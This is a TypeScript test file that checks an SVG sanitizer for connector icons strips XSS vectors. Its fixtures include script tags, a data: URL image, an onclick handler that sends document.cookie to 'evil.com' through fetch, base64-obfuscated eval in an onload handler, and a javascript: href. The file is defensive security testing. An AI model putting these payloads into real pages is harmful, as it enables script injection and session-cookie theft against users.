/**
 * Security tests for SVG sanitization in connector icons.
 *
 * These tests ensure that malicious SVG content is properly stripped
 * when connector icons are rendered, preventing XSS attacks.
 *
 * NOTE: This file intentionally contains malicious payloads (javascript: URLs,
 * XSS vectors) to verify they are properly sanitized. These are test fixtures,
 * not executable code.
 */
/* oxlint-disable sonarjs/code-eval -- Security test file: malicious payloads are test fixtures */
import { describe, expect, it } from "vite-plus/test";
import { sanitizeSvg } from "./svg-sanitization";

describe("SVG Sanitization Security", () => {
  describe("sanitizeSvg", () => {
    it("should strip foreignObject elements (can embed HTML)", () => {
      const maliciousSvg = `<svg xmlns="http://www.w3.org/2000/svg">
        <foreignObject>
          <div xmlns="http://www.w3.org/1999/xhtml">
            <script>alert('XSS')</script>
          </div>
        </foreignObject>
        <path d="M12 2"/>
      </svg>`;

      const result = sanitizeSvg(maliciousSvg);

      expect(result).not.toContain("<foreignObject");
      expect(result).not.toContain("<div");
      expect(result).not.toContain("<script");
      expect(result).toContain("<path");
    });

    it("should strip image tags entirely (not in allowlist)", () => {
      const maliciousSvg = `<svg xmlns="http://www.w3.org/2000/svg">
        <image href="data:text/html,<script>alert('XSS')</script>"/>
        <path d="M12 2"/>
      </svg>`;

      const result = sanitizeSvg(maliciousSvg);

      // image tag is not in our allowlist, so it gets removed entirely
      expect(result).not.toContain("<image");
      expect(result).toContain("<path");
    });

    it("should strip style attributes entirely (not in allowlist)", () => {
      // Note: style attribute is intentionally not in our allowlist because
      // it can contain CSS expressions with javascript: URLs
      const svgWithStyle = `<svg xmlns="http://www.w3.org/2000/svg">
        <path d="M12 2" style="fill: red"/>
      </svg>`;

      const result = sanitizeSvg(svgWithStyle);

      // style attribute is not in our allowlist, so it gets removed
      // This is by design - use fill/stroke attributes instead
      expect(result).not.toContain("style=");
      expect(result).toContain("<path");
      expect(result).toContain('d="M12 2"');
    });

    it("should handle complex nested malicious content", () => {
      const maliciousSvg = `<svg xmlns="http://www.w3.org/2000/svg">
        <defs>
          <script>window.stolen = document.cookie</script>
        </defs>
        <g onclick="fetch('evil.com?c='+document.cookie)">
          <path d="M12 2" onload="eval(atob('YWxlcnQoJ1hTUycp'))"/>
          <animate attributeName="href" values="javascript:alert(1)"/>
        </g>
      </svg>`;

      const result = sanitizeSvg(maliciousSvg);

      expect(result).not.toContain("<script");
      expect(result).not.toContain("onclick");
      expect(result).not.toContain("onload");
      expect(result).not.toContain("javascript:");
      expect(result).not.toContain("fetch");
      expect(result).not.toContain("eval");
      expect(result).toContain("<path");
      expect(result).toContain("<g");
      expect(result).toContain("<defs");
    });
  });
});
